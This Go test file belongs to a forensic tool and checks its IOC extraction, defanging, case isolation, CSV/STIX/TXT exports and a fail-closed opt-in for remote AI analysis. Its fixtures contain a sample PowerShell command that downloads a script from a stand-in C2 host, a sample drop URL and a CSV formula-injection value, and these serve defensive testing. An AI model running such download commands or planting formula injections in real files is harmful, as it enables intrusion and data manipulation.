package api

import (
	"bytes"
	"encoding/csv"
	"encoding/json"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"testing"
	"time"

	"tracefall/internal/egress"
	"tracefall/internal/model"
)

func seedIOCCase(t *testing.T, svc *Service, caseName string, events []model.Event, findings []model.Finding, corrs []model.Correlation) model.Case {
	t.Helper()
	c, err := svc.CreateCase(caseName, "IOC test case")
	if err != nil {
		t.Fatalf("CreateCase: %v", err)
	}
	now := time.Date(2026, 5, 10, 12, 0, 0, 0, time.UTC)
	col := model.Collection{
		ID:              "col-" + c.ID,
		CaseID:          c.ID,
		CreatedAt:       now,
		SourceType:      model.SourceTypeLocalPath,
		IngestionStatus: model.CollectionStatusIngested,
	}
	sf := model.SourceFile{
		ID:               "sf-" + c.ID,
		CaseID:           c.ID,
		CollectionID:     col.ID,
		OriginalFilename: "evtx.csv",
		Path:             "evtx.csv",
		ArtifactType:     model.ArtifactWindowsEventLog,
		Parser:           "evtxcsv@1",
		Supported:        true,
		ImportStatus:     model.SourceFileImported,
		DiscoveredAt:     now,
	}
	if err := svc.store.CreateCollectionWithSourceFiles(col, []model.SourceFile{sf}); err != nil {
		t.Fatalf("CreateCollectionWithSourceFiles: %v", err)
	}
	for i := range events {
		if events[i].CaseID == "" {
			events[i].CaseID = c.ID
		}
		if events[i].CollectionID == "" {
			events[i].CollectionID = col.ID
		}
		if events[i].SourceFileID == "" {
			events[i].SourceFileID = sf.ID
		}
		if events[i].ArtifactType == "" {
			events[i].ArtifactType = model.ArtifactWindowsEventLog
		}
		if events[i].Parser == "" {
			events[i].Parser = "evtxcsv@1"
		}
	}
	if len(events) > 0 {
		if err := svc.store.SaveEvents(events); err != nil {
			t.Fatalf("SaveEvents: %v", err)
		}
	}
	for i := range findings {
		if findings[i].CaseID == "" {
			findings[i].CaseID = c.ID
		}
	}
	if len(findings) > 0 {
		if err := svc.store.SaveFindings(findings); err != nil {
			t.Fatalf("SaveFindings: %v", err)
		}
	}
	for i := range corrs {
		if corrs[i].CaseID == "" {
			corrs[i].CaseID = c.ID
		}
	}
	if len(corrs) > 0 {
		if err := svc.store.SaveCorrelations(corrs); err != nil {
			t.Fatalf("SaveCorrelations: %v", err)
		}
	}
	return c
}

func TestIOC_ExtractionAllTypesAndPublicIPFilter(t *testing.T) {
	svc := newTestService(t)
	mux := routerFor(svc)

	t1 := time.Date(2026, 5, 10, 9, 0, 0, 0, time.UTC)
	t2 := time.Date(2026, 5, 10, 9, 5, 0, 0, time.UTC)
	t3 := time.Date(2026, 5, 10, 9, 10, 0, 0, time.UTC)

	sha256Val := "a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef0"
	sha1Val := "1234567890abcdef1234567890abcdef12345678"
	md5Val := "0f1e2d3c4b5a69788796a5b4c3d2e1f0"

	events := []model.Event{
		{
			ID:          "ev-1",
			Timestamp:   t1,
			EventType:   model.EventProcessCreate,
			ProcessName: "powershell.exe",
			ProcessPath: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
			CommandLine: `powershell.exe -nop -c "iwr https://c2.malicious.example/stage2.ps1; ping 45.33.32.156; ping 192.168.1.5; ping 203.0.113.77"`,
			Extra: map[string]string{
				"hashes":    "SHA256=" + strings.ToUpper(sha256Val) + ",SHA1=" + sha1Val + ",MD5=" + md5Val + ",IMPHASH=deadbeefdeadbeefdeadbeefdeadbeef",
				"ntlm_hash": "8846f7eaee8fb117ad06bdd830b7586c", // must NOT be extracted
			},
		},
		{
			ID:            "ev-2",
			Timestamp:     t2,
			EventType:     model.EventNetworkConnection,
			ProcessPath:   `C:\Users\analyst\AppData\Local\Temp\dropper.exe`,
			NetworkSource: "10.1.10.42",   // RFC1918 -> filtered
			NetworkDest:   "45.33.32.156", // Public IPv4 -> kept (2nd sighting)
			Extra: map[string]string{
				"remote_ip":   "2606:2800:220:1:248:1893:25c8:1946", // Public IPv6 -> kept
				"source_ip":   "127.0.0.1",                          // Loopback -> filtered
				"client_ip":   "169.254.1.1",                        // Link-local -> filtered
				"server_ip":   "224.0.0.1",                          // Multicast -> filtered
				"src_ip":      "198.51.100.23",                      // RFC 5737 doc -> filtered
				"dst_ip":      "2001:db8::1",                        // RFC 3849 doc IPv6 -> filtered
				"ip_address":  "fe80::1",                            // IPv6 link-local -> filtered
				"ip":          "fc00::1",                            // IPv6 ULA -> filtered
				"remote_host": "c2.malicious.example",
				"sha256":      "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", // empty-file hash -> trivial, excluded
			},
		},
		{
			ID:           "ev-3",
			Timestamp:    t3,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `Software\Microsoft\Windows\CurrentVersion\Run\UpdaterSvc`,
			FilePath:     `C:\Users\analyst\AppData\Local\Temp\dropper.exe`,
			Extra: map[string]string{
				"value_name": "UpdaterSvc",
				"value_data": `C:\Users\analyst\AppData\Local\Temp\dropper.exe`,
			},
		},
		{
			ID:        "ev-4",
			Timestamp: t3,
			EventType: model.EventScheduledTaskCreate,
			Extra: map[string]string{
				"task_name": "BrowserTelemetryHelper",
			},
		},
		{
			// Correlated event linked to ev-2 via correlation (not directly listed on finding)
			ID:        "ev-5",
			Timestamp: t3,
			EventType: model.EventServiceInstall,
			Extra: map[string]string{
				"service_name": "PersistHelperSvc",
				"dns_query":    "exfil.malicious.example",
			},
		},
		{
			// Unrelated benign event NOT cited by any finding or overlapping correlation -> must NOT appear
			ID:          "ev-benign",
			Timestamp:   t1,
			EventType:   model.EventNetworkConnection,
			NetworkDest: "93.184.216.34",
			FilePath:    `C:\Users\analyst\AppData\Local\Temp\benign_uncited.exe`,
		},
	}

	findings := []model.Finding{
		{
			ID:               "f-crit",
			RuleID:           "encoded-powershell",
			Title:            "Suspicious PowerShell Download",
			Severity:         model.SeverityCritical,
			Confidence:       model.ConfidenceHigh,
			SupportingEvents: []string{"ev-1", "ev-2"},
			FirstSeen:        t1,
			LastSeen:         t2,
		},
		{
			ID:               "f-high",
			RuleID:           "run-key-persistence",
			Title:            "Persistence Installed",
			Severity:         model.SeverityHigh,
			Confidence:       model.ConfidenceMedium,
			SupportingEvents: []string{"ev-3", "ev-4"},
			FirstSeen:        t3,
			LastSeen:         t3,
		},
	}
	corrs := []model.Correlation{
		{
			ID:        "corr-1",
			Type:      model.CorrelationActivityChain,
			Title:     "Execution to service persistence",
			EventIDs:  []string{"ev-2", "ev-5"},
			FirstSeen: t2,
			LastSeen:  t3,
		},
	}

	c := seedIOCCase(t, svc, "IOC Full Coverage", events, findings, corrs)

	var resp CaseIOCsResponse
	rec := doJSON(t, mux, "GET", "/api/cases/"+c.ID+"/iocs", nil, &resp)
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /iocs: status %d body=%s", rec.Code, rec.Body.String())
	}
	if resp.CaseID != c.ID {
		t.Fatalf("case_id = %q, want %q", resp.CaseID, c.ID)
	}
	if resp.Total != len(resp.IOCs) || resp.Total == 0 {
		t.Fatalf("total=%d len(iocs)=%d", resp.Total, len(resp.IOCs))
	}

	byKey := map[string]IOC{}
	for _, ioc := range resp.IOCs {
		byKey[ioc.Type+":"+ioc.Value] = ioc
	}

	// Verify every supported IOC type is extracted with expected defanging and counts.
	wantPresent := []struct {
		key      string
		defanged string
		minCount int
		wantSev  string
	}{
		{IOCTypeSHA256 + ":" + sha256Val, sha256Val, 1, model.SeverityCritical},
		{IOCTypeSHA1 + ":" + sha1Val, sha1Val, 1, model.SeverityCritical},
		{IOCTypeMD5 + ":" + md5Val, md5Val, 1, model.SeverityCritical},
		{IOCTypeIPv4 + ":45.33.32.156", "45[.]33[.]32[.]156", 2, model.SeverityCritical},
		{IOCTypeIPv6 + ":2606:2800:220:1:248:1893:25c8:1946", "2606[:]2800[:]220[:]1[:]248[:]1893[:]25c8[:]1946", 1, model.SeverityCritical},
		{IOCTypeDomain + ":c2.malicious.example", "c2[.]malicious[.]example", 2, model.SeverityCritical},
		{IOCTypeDomain + ":exfil.malicious.example", "exfil[.]malicious[.]example", 1, model.SeverityCritical},
		{IOCTypeURL + ":https://c2.malicious.example/stage2.ps1", "hxxps://c2[.]malicious[.]example/stage2.ps1", 1, model.SeverityCritical},
		{IOCTypeFilePath + `:` + `C:\Users\analyst\AppData\Local\Temp\dropper.exe`, `C:\Users\analyst\AppData\Local\Temp\dropper.exe`, 2, model.SeverityCritical},
		{IOCTypePersistence + `:` + `Software\Microsoft\Windows\CurrentVersion\Run\UpdaterSvc`, `Software\Microsoft\Windows\CurrentVersion\Run\UpdaterSvc`, 1, model.SeverityHigh},
		{IOCTypePersistence + `:ScheduledTask: BrowserTelemetryHelper`, `ScheduledTask: BrowserTelemetryHelper`, 1, model.SeverityHigh},
		{IOCTypePersistence + `:Service: PersistHelperSvc`, `Service: PersistHelperSvc`, 1, model.SeverityCritical},
	}
	for _, w := range wantPresent {
		got, ok := byKey[w.key]
		if !ok {
			t.Errorf("missing expected IOC %q (got keys: %v)", w.key, resp.Counts)
			continue
		}
		if got.Defanged != w.defanged {
			t.Errorf("IOC %s defanged = %q, want %q", w.key, got.Defanged, w.defanged)
		}
		if got.Count < w.minCount {
			t.Errorf("IOC %s count = %d, want >= %d", w.key, got.Count, w.minCount)
		}
		if got.Severity != w.wantSev {
			t.Errorf("IOC %s severity = %q, want %q", w.key, got.Severity, w.wantSev)
		}
		if len(got.FindingIDs) == 0 || len(got.FindingTitles) == 0 {
			t.Errorf("IOC %s missing finding attribution: %+v", w.key, got)
		}
	}

	// Verify private/loopback/link-local/multicast/documentation IPs, NTLM, trivial hashes,
	// routine Windows binaries, and uncited events are NOT leaked into IOCs.
	for _, forbidden := range []string{
		"10.1.10.42", "192.168.1.5", "127.0.0.1", "169.254.1.1", "224.0.0.1",
		"198.51.100.23", "203.0.113.77", "2001:db8::1", "fe80::1", "fc00::1",
		"8846f7eaee8fb117ad06bdd830b7586c",
		"e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
		"93.184.216.34",
		"benign_uncited.exe",
		"powershell.exe",
	} {
		for _, ioc := range resp.IOCs {
			if strings.Contains(strings.ToLower(ioc.Value), strings.ToLower(forbidden)) {
				t.Errorf("forbidden indicator %q appeared in IOC %+v", forbidden, ioc)
			}
		}
	}
}

func TestIOC_StrictCaseIsolation(t *testing.T) {
	svc := newTestService(t)
	mux := routerFor(svc)
	now := time.Date(2026, 5, 11, 10, 0, 0, 0, time.UTC)

	caseB := seedIOCCase(t, svc, "Case B Secret", []model.Event{
		{
			ID:          "ev-case-b-only",
			Timestamp:   now,
			EventType:   model.EventNetworkConnection,
			NetworkDest: "1.1.1.1",
			Extra:       map[string]string{"domain": "secret-case-b.example"},
		},
	}, []model.Finding{
		{
			ID:               "f-b",
			RuleID:           "beacon",
			Title:            "Case B Beacon",
			Severity:         model.SeverityHigh,
			SupportingEvents: []string{"ev-case-b-only"},
			FirstSeen:        now,
			LastSeen:         now,
		},
	}, nil)

	// Even if Case A's finding references Case B's event ID, strict CaseID filtering
	// must prevent any cross-case leak!
	caseA := seedIOCCase(t, svc, "Case A Isolated", []model.Event{
		{
			ID:          "ev-case-a-only",
			Timestamp:   now,
			EventType:   model.EventNetworkConnection,
			NetworkDest: "8.8.8.8",
			Extra:       map[string]string{"domain": "alpha-case-a.example"},
		},
	}, []model.Finding{
		{
			ID:               "f-a",
			RuleID:           "beacon",
			Title:            "Case A Beacon",
			Severity:         model.SeverityHigh,
			SupportingEvents: []string{"ev-case-a-only", "ev-case-b-only"},
			FirstSeen:        now,
			LastSeen:         now,
		},
	}, nil)

	for _, ep := range []string{
		"/api/cases/" + caseA.ID + "/iocs",
		"/api/cases/" + caseA.ID + "/export/iocs.csv",
		"/api/cases/" + caseA.ID + "/export/iocs.stix.json",
		"/api/cases/" + caseA.ID + "/export/iocs.txt",
	} {
		rec := rawGet(t, mux, ep)
		if rec.Code != http.StatusOK {
			t.Fatalf("%s: status %d body=%s", ep, rec.Code, rec.Body.String())
		}
		body := rec.Body.String()
		if strings.Contains(body, "secret-case-b") || strings.Contains(body, "1.1.1.1") || strings.Contains(body, "1[.]1[.]1[.]1") {
			t.Errorf("%s leaked IOC from case %s: %s", ep, caseB.ID, body)
		}
		if !strings.Contains(body, "alpha-case-a") {
			t.Errorf("%s missing Case A IOC: %s", ep, body)
		}
	}

	// Unknown case must return 404 on every IOC endpoint.
	for _, ep := range []string{
		"/api/cases/nonexistent/iocs",
		"/api/cases/nonexistent/export/iocs.csv",
		"/api/cases/nonexistent/export/iocs.stix.json",
		"/api/cases/nonexistent/export/iocs.txt",
	} {
		if rec := rawGet(t, mux, ep); rec.Code != http.StatusNotFound {
			t.Errorf("%s: status %d, want 404", ep, rec.Code)
		}
	}
}

func TestIOC_ExportsDeterministicCSV_STIX_TXT(t *testing.T) {
	svc := newTestService(t)
	mux := routerFor(svc)
	now := time.Date(2026, 5, 12, 8, 30, 0, 0, time.UTC)
	sha256Val := "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

	c := seedIOCCase(t, svc, "Deterministic Exports", []model.Event{
		{
			ID:          "ev-exp-1",
			Timestamp:   now,
			EventType:   model.EventFileCreate,
			FilePath:    `C:\Users\Public\O'Brien\payload.exe`,
			NetworkDest: "45.33.32.156",
			CommandLine: `https://drop.evil.example/a.bin`,
			Extra: map[string]string{
				"sha256": sha256Val,
			},
		},
		{
			ID:           "ev-exp-2",
			Timestamp:    now,
			EventType:    model.EventRegistryRunKey,
			RegistryPath: `=HYPERLINK("http://evil.example","click")`,
			Extra: map[string]string{
				"value_name": "",
			},
		},
	}, []model.Finding{
		{
			ID:               "f-exp-1",
			RuleID:           "test-rule",
			Title:            "Payload Drop & Formula Persistence",
			Severity:         model.SeverityHigh,
			SupportingEvents: []string{"ev-exp-1", "ev-exp-2"},
			FirstSeen:        now,
			LastSeen:         now,
		},
	}, nil)

	// 1. CSV: deterministic, exact header, formula injection neutralized.
	csv1 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.csv")
	csv2 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.csv")
	if csv1.Code != http.StatusOK || !bytes.Equal(csv1.Body.Bytes(), csv2.Body.Bytes()) {
		t.Fatalf("CSV export not OK or not byte-identical: code=%d", csv1.Code)
	}
	rows, err := csv.NewReader(bytes.NewReader(csv1.Body.Bytes())).ReadAll()
	if err != nil {
		t.Fatalf("invalid CSV: %v", err)
	}
	wantHeader := "type,value,defanged,severity,count,first_seen,last_seen,finding_ids"
	if got := strings.Join(rows[0], ","); got != wantHeader {
		t.Fatalf("CSV header = %q, want %q", got, wantHeader)
	}
	foundSafeFormula := false
	for _, r := range rows[1:] {
		if r[0] == IOCTypePersistence && strings.HasPrefix(r[1], "'=HYPERLINK") {
			foundSafeFormula = true
		}
	}
	if !foundSafeFormula {
		t.Errorf("CSV formula-injection cell was not neutralized with leading quote: %+v", rows)
	}

	// 2. STIX 2.1: byte-identical, valid bundle/spec_version/UUIDv5/patterns/escaping.
	stix1 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.stix.json")
	stix2 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.stix.json")
	if stix1.Code != http.StatusOK || !bytes.Equal(stix1.Body.Bytes(), stix2.Body.Bytes()) {
		t.Fatalf("STIX export not OK or not byte-identical: code=%d", stix1.Code)
	}
	var bundle STIXBundle
	if err := json.Unmarshal(stix1.Body.Bytes(), &bundle); err != nil {
		t.Fatalf("invalid STIX JSON: %v", err)
	}
	if bundle.Type != "bundle" || bundle.SpecVersion != "2.1" || !strings.HasPrefix(bundle.ID, "bundle--") {
		t.Fatalf("unexpected STIX bundle envelope: %+v", bundle)
	}
	patterns := map[string]string{}
	for _, obj := range bundle.Objects {
		if obj.Type != "indicator" || obj.SpecVersion != "2.1" || obj.PatternType != "stix" || obj.PatternVersion != "2.1" {
			t.Errorf("invalid STIX indicator metadata: %+v", obj)
		}
		if !strings.HasPrefix(obj.ID, "indicator--") || obj.ValidFrom == "" || obj.Created == "" {
			t.Errorf("missing required STIX fields: %+v", obj)
		}
		patterns[obj.Pattern] = obj.ID
	}
	for _, wantPat := range []string{
		`[file:hashes.'SHA-256' = '` + sha256Val + `']`,
		`[ipv4-addr:value = '45.33.32.156']`,
		`[domain-name:value = 'drop.evil.example']`,
		`[url:value = 'https://drop.evil.example/a.bin']`,
		`[file:name = 'C:\\Users\\Public\\O\'Brien\\payload.exe']`,
	} {
		if _, ok := patterns[wantPat]; !ok {
			t.Errorf("missing expected STIX pattern %s (got %v)", wantPat, patterns)
		}
	}

	// 3. Defanged TXT: grouped, defanged, no raw http:// or https://, byte-identical.
	txt1 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.txt")
	txt2 := rawGet(t, mux, "/api/cases/"+c.ID+"/export/iocs.txt")
	if txt1.Code != http.StatusOK || !bytes.Equal(txt1.Body.Bytes(), txt2.Body.Bytes()) {
		t.Fatalf("TXT export not OK or not byte-identical: code=%d", txt1.Code)
	}
	txtBody := txt1.Body.String()
	for _, want := range []string{"## SHA-256", "## IPv4 (Public)", "45[.]33[.]32[.]156", "hxxps://drop[.]evil[.]example/a.bin"} {
		if !strings.Contains(txtBody, want) {
			t.Errorf("TXT export missing %q:\n%s", want, txtBody)
		}
	}
	if strings.Contains(txtBody, "http://") || strings.Contains(txtBody, "https://") {
		t.Errorf("TXT export leaked raw http(s):// URL:\n%s", txtBody)
	}

	// 4. Exports are recorded in the audit log.
	audit, err := svc.store.ListAuditLog(c.ID)
	if err != nil {
		t.Fatal(err)
	}
	exportAudits := 0
	for _, a := range audit {
		if a.Action == model.AuditExport && strings.Contains(a.Summary, "IOCs exported") {
			exportAudits++
		}
	}
	if exportAudits < 3 {
		t.Errorf("expected >= 3 IOC export audit entries, got %d", exportAudits)
	}
}

func TestIOC_HTMLReportIncludesDefangedIOCSummaryAndOmittedWhenEmpty(t *testing.T) {
	_, mux, analyzed := reportCase(t)
	html := rawGet(t, mux, "/api/cases/"+analyzed.ID+"/report.html").Body.String()
	start := strings.Index(html, "Indicators of compromise (defanged summary)")
	if start < 0 {
		t.Fatalf("analyzed report missing IOC summary section")
	}
	end := strings.Index(html[start:], "<h2>2. Evidence inventory</h2>")
	if end < 0 {
		t.Fatalf("analyzed report missing section 2 boundary after IOC summary")
	}
	iocSection := html[start : start+end]
	if !strings.Contains(iocSection, "hxxp://203[.]0[.]113[.]77/update.ps1") {
		t.Errorf("analyzed report IOC summary missing defanged URL IOC:\n%s", iocSection)
	}
	if strings.Contains(iocSection, "http://") || strings.Contains(iocSection, "https://") {
		t.Errorf("analyzed report IOC summary leaked raw http(s):// URL:\n%s", iocSection)
	}

	// Empty case (0 IOCs) must cleanly omit the IOC summary table.
	emptyMux := newTestRouter(t)
	emptyCase := mustCreateCase(t, emptyMux, "Empty No IOCs")
	emptyHTML := rawGet(t, emptyMux, "/api/cases/"+emptyCase.ID+"/report.html").Body.String()
	if strings.Contains(emptyHTML, "Indicators of compromise (defanged summary)") {
		t.Errorf("empty case report must omit IOC summary table when 0 IOCs")
	}
}

func TestAIOptIn_CreateCaseFailClosedAndExplicitOptIn(t *testing.T) {
	svc := newTestService(t)
	mux := routerFor(svc)

	// 1. Default (omitted) and explicit false remain 100% fail-closed (egress=none).
	for _, body := range []map[string]any{
		{"name": "Default Fail Closed", "description": "no flag"},
		{"name": "Explicit False Fail Closed", "description": "false flag", "allow_pseudonymized_ai": false},
	} {
		var c model.Case
		rec := doJSON(t, mux, "POST", "/api/cases", body, &c)
		if rec.Code != http.StatusCreated {
			t.Fatalf("create case: %d %s", rec.Code, rec.Body.String())
		}
		lvl, err := svc.EgressLevel(c.ID)
		if err != nil {
			t.Fatal(err)
		}
		if lvl != egress.None {
			t.Errorf("case %q egress = %q, want %q (must fail closed)", c.Name, lvl, egress.None)
		}
		audit, _ := svc.store.ListAuditLog(c.ID)
		for _, a := range audit {
			if a.Action == model.AuditEgressChanged {
				t.Errorf("case %q recorded unexpected egress change audit entry: %+v", c.Name, a)
			}
		}
	}

	// 2. Explicit allow_pseudonymized_ai: true sets egress=pseudonymized via audited path.
	var optIn model.Case
	rec := doJSON(t, mux, "POST", "/api/cases", map[string]any{
		"name":                   "Explicit Opt In Case",
		"description":            "opt in",
		"allow_pseudonymized_ai": true,
	}, &optIn)
	if rec.Code != http.StatusCreated {
		t.Fatalf("create opt-in case: %d %s", rec.Code, rec.Body.String())
	}
	lvl, err := svc.EgressLevel(optIn.ID)
	if err != nil {
		t.Fatal(err)
	}
	if lvl != egress.Pseudonymized {
		t.Fatalf("opt-in case egress = %q, want %q", lvl, egress.Pseudonymized)
	}
	audit, err := svc.store.ListAuditLog(optIn.ID)
	if err != nil {
		t.Fatal(err)
	}
	sawEgressAudit := false
	for _, a := range audit {
		if a.Action == model.AuditEgressChanged && strings.Contains(a.Summary, "pseudonymized") {
			sawEgressAudit = true
		}
	}
	if !sawEgressAudit {
		t.Errorf("opt-in case did not record AuditEgressChanged in audit trail: %+v", audit)
	}
}

func TestPipeline_AllowPseudonymizedAIOptInAndFailClosedDefault(t *testing.T) {
	svc := newTestService(t)
	svc.pipe.poll = 10 * time.Millisecond
	mux := routerFor(svc)
	startWorker(t, svc)

	// Remote (non-local) LLM stub requires egress >= pseudonymized.
	stub := newLLMStub(t, svc, false)
	stub.answer = func(user string) (int, string) {
		h := hostTokRe.FindString(user)
		if h == "" {
			h = "[HOST_1]"
		}
		return http.StatusOK, chatBody("Remote model summarized activity on " + h + ". [F1]")
	}

	// 1. Default (allow_pseudonymized_ai omitted): MUST fail closed -> skipped_egress, 0 LLM calls.
	cDefault := mustCreateCase(t, mux, "Pipeline Fail Closed")
	_, jobDef := enqueue(t, mux, cDefault.ID, map[string]any{"local_path": synthPath})
	doneDef := waitPipelineJob(t, mux, cDefault.ID, jobDef.ID)
	if doneDef.Status != model.JobSucceeded {
		t.Fatalf("default job failed: %+v", doneDef)
	}
	if doneDef.Result["ai_status"] != PipelineAISkippedEgress {
		t.Fatalf("default ai_status = %v, want %q", doneDef.Result["ai_status"], PipelineAISkippedEgress)
	}
	if lvl, _ := svc.EgressLevel(cDefault.ID); lvl != egress.None {
		t.Fatalf("default pipeline changed egress to %q, want %q", lvl, egress.None)
	}
	if stub.count() != 0 {
		t.Fatalf("remote LLM called %d times without opt-in", stub.count())
	}

	// 2. Explicit allow_pseudonymized_ai: true raises egress from none -> pseudonymized (audited)
	//    before StageEnrich runs, enabling pseudonymized AI narrative + review.
	cOptIn := mustCreateCase(t, mux, "Pipeline Explicit Opt In")
	_, jobOpt := enqueue(t, mux, cOptIn.ID, map[string]any{
		"local_path":             synthPath,
		"allow_pseudonymized_ai": true,
	})
	doneOpt := waitPipelineJob(t, mux, cOptIn.ID, jobOpt.ID)
	if doneOpt.Status != model.JobSucceeded {
		t.Fatalf("opt-in job failed: %+v", doneOpt)
	}
	if doneOpt.Result["ai_status"] != PipelineAIAdded || doneOpt.Result["ai_insight_added"] != true {
		t.Fatalf("opt-in pipeline ai_status = %v (added=%v), want added/true", doneOpt.Result["ai_status"], doneOpt.Result["ai_insight_added"])
	}
	if lvl, _ := svc.EgressLevel(cOptIn.ID); lvl != egress.Pseudonymized {
		t.Fatalf("opt-in pipeline egress = %q, want %q", lvl, egress.Pseudonymized)
	}
	audit, _ := svc.store.ListAuditLog(cOptIn.ID)
	sawAudit := false
	for _, a := range audit {
		if a.Action == model.AuditEgressChanged && strings.Contains(a.Summary, "pseudonymized") {
			sawAudit = true
		}
	}
	if !sawAudit {
		t.Errorf("pipeline opt-in did not record AuditEgressChanged: %+v", audit)
	}
	if stub.count() == 0 {
		t.Errorf("expected remote LLM to be called after explicit opt-in")
	}
}

func TestUI_IOCExportsAIOptInAndLightResponsiveCSS(t *testing.T) {
	node := requireNode(t)
	src := appJS(t)
	s := string(src)

	// 1. Export dropdown links for all 3 IOC export formats + unchecked opt-in checkboxes.
	for _, want := range []string{
		`/api/cases/${caseId}/export/iocs.csv`,
		`/api/cases/${caseId}/export/iocs.stix.json`,
		`/api/cases/${caseId}/export/iocs.txt`,
		`id="new-case-allow-ai"`,
		`id="upload-allow-ai"`,
		`allow_pseudonymized_ai`,
	} {
		if !strings.Contains(s, want) {
			t.Errorf("app.js missing %q", want)
		}
	}
	// Fail-closed UI invariant: neither opt-in checkbox may have the checked attribute in HTML!
	for _, forbidden := range []string{
		`id="new-case-allow-ai" checked`,
		`id="upload-allow-ai" checked`,
	} {
		if strings.Contains(s, forbidden) {
			t.Errorf("app.js must keep AI opt-in unchecked by default; found %q", forbidden)
		}
	}

	// 2. Node assertion: skipped_egress renders 1-click link to #/cases/{caseId}/external.
	js := `const assert = require('node:assert/strict');
function fmtCount(n) { return String(n ?? 0); }
`
	for _, decl := range []string{
		"function esc(",
		"function uploadStep(",
		"function safeReportPath(",
		"function renderPipelineAIStatus(",
		"function renderPipelineOutcome(",
	} {
		js += "\n" + decl + memoryUIFn(t, src, decl) + "\n"
	}
	js += `
const skippedHtml = renderPipelineOutcome({
  case_id: "case-999",
  status: "succeeded",
  stage: "complete",
  attempts: 1,
  result: {
    files_imported: 3,
    events: 15,
    analyzed: true,
    findings: 2,
    correlations: 1,
    ai_status: "skipped_egress",
    ai_insight_added: false,
    report_file: "report-ok.zip",
    report_html_path: "/api/cases/case-999/report.html"
  }
});
assert.ok(skippedHtml.includes('href="#/cases/case-999/external"'), "skipped_egress missing 1-click external egress link");
assert.ok(skippedHtml.includes("AI skipped (egress policy)"), "skipped_egress badge missing");
`
	if out, err := exec.Command(node, "-e", js).CombinedOutput(); err != nil {
		t.Fatalf("node skipped_egress UI test failed: %v\n%s", err, string(out))
	}

	// 3. Light mode and responsive Tablet (768px) / Mobile (480px) CSS selectors.
	cssBytes, err := os.ReadFile("../web/static/style.css")
	if err != nil {
		t.Fatal(err)
	}
	css := string(cssBytes)
	for _, want := range []string{
		`:root[data-theme="light"] .upload-dropzone`,
		`:root[data-theme="light"] .pipeline-report-ready`,
		`:root[data-theme="light"] .pipeline-report-actions a.btn-link`,
		`:root[data-theme="light"] .user-bar a[href="#/settings/integrations"]`,
		`:root[data-theme="light"] .analyst-assessment`,
		`:root[data-theme="light"] .dropdown-menu`,
		`:root[data-theme="light"] .investigation-row`,
		`@media (max-width: 768px)`,
		`@media (max-width: 480px)`,
	} {
		if !strings.Contains(css, want) {
			t.Errorf("style.css missing light/responsive rule %q", want)
		}
	}
}

func TestIOC_StripsURLUserinfoCredentials(t *testing.T) {
	var got []string
	extractURLValue("https://admin:SuperSecret42@downloads.example.test/stage.ps1", func(iocType, val string) {
		if iocType == IOCTypeURL {
			got = append(got, val)
		}
	})
	if len(got) != 1 || got[0] != "https://downloads.example.test/stage.ps1" {
		t.Fatalf("extractURLValue kept userinfo: %v", got)
	}
	def := defangURL("https://admin:SuperSecret42@downloads.example.test/stage.ps1")
	if strings.Contains(def, "SuperSecret42") || strings.Contains(def, "admin@") {
		t.Fatalf("defangURL leaked userinfo: %q", def)
	}
	if def != "hxxps://downloads[.]example[.]test/stage.ps1" {
		t.Fatalf("defangURL = %q, want clean defanged URL without userinfo", def)
	}
}
